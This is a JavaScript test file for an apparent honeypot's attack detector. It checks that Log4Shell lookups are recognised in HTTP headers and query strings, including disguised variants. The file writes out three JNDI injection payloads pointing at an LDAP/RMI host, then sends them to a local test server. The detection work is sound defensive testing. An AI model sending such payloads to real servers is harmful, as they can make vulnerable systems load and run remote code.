import { test } from 'node:test';
import assert from 'node:assert/strict';
import { connect } from 'node:net';
import { loadConfig } from '../src/config.js';
import { startApp } from '../src/app.js';

const SECRET = 'test-secret-test-secret-test-secret';
const start = (env = {}) => startApp(loadConfig({ TRAP_PORT: '0', DASH_PORT: '0', TRAP_DELAY_MS: '0', ...env }), SECRET, { persist: false });
// Sends the bytes as they are and waits until the server hangs up.
const raw = (port, text) => new Promise((resolve, reject) => { let out = ''; const s = connect(port, '127.0.0.1', () => s.write(text)); s.setTimeout(3000, () => s.destroy()).on('data', (c) => { out += c; }).on('close', () => resolve(out)).on('error', reject); });

import { ATTACKS, headerAttacks, techniquesOf } from '../src/learn.js';

test('Log4Shell is recognised in any header, also when it is disguised', async () => {
  const LOOKUPS = ['${jndi:ldap://192.0.2.9/a}', '${${::-j}${::-n}di:ldap://192.0.2.9/a}', '${${lower:j}ndi:rmi://192.0.2.9/a}'];
  for (const s of LOOKUPS) {
    for (const name of ['x-api-version', 'referer', 'x-forwarded-for', 'authorization', 'cookie']) assert.deepEqual(headerAttacks({ [name]: `a ${s}` }), ['Log4Shell'], `${name}: ${s}`);
    assert.deepEqual(techniquesOf({ method: 'GET', path: '/', query: `?q=${encodeURIComponent(s)}`, body: '', ua: '' }), ['Log4Shell'], s);
  }
  assert.ok(ATTACKS.has('Log4Shell'));
  // What an ordinary browser sends, with its quotes and semicolons.
  assert.deepEqual(headerAttacks({ 'sec-ch-ua': '"Chromium";v="140", "Not=A?Brand";v="24"', cookie: "a=1; b='x'", accept: 'text/html;q=0.9', 'if-none-match': 'W/"${a}"', 'set-cookie': ['a', 'b'] }), []);

  const app = await start();
  try {
    await raw(app.port, `GET / HTTP/1.1\r\nHost: www.tarnwick.localhost\r\nX-Api-Version: ${LOOKUPS[0]}\r\nUser-Agent: ${LOOKUPS[0]}\r\nConnection: close\r\n\r\n`);
    assert.deepEqual([...[...app.telemetry.sessions.values()][0].techniques], [['Log4Shell', 1]]);
  } finally { await app.close(); }
});
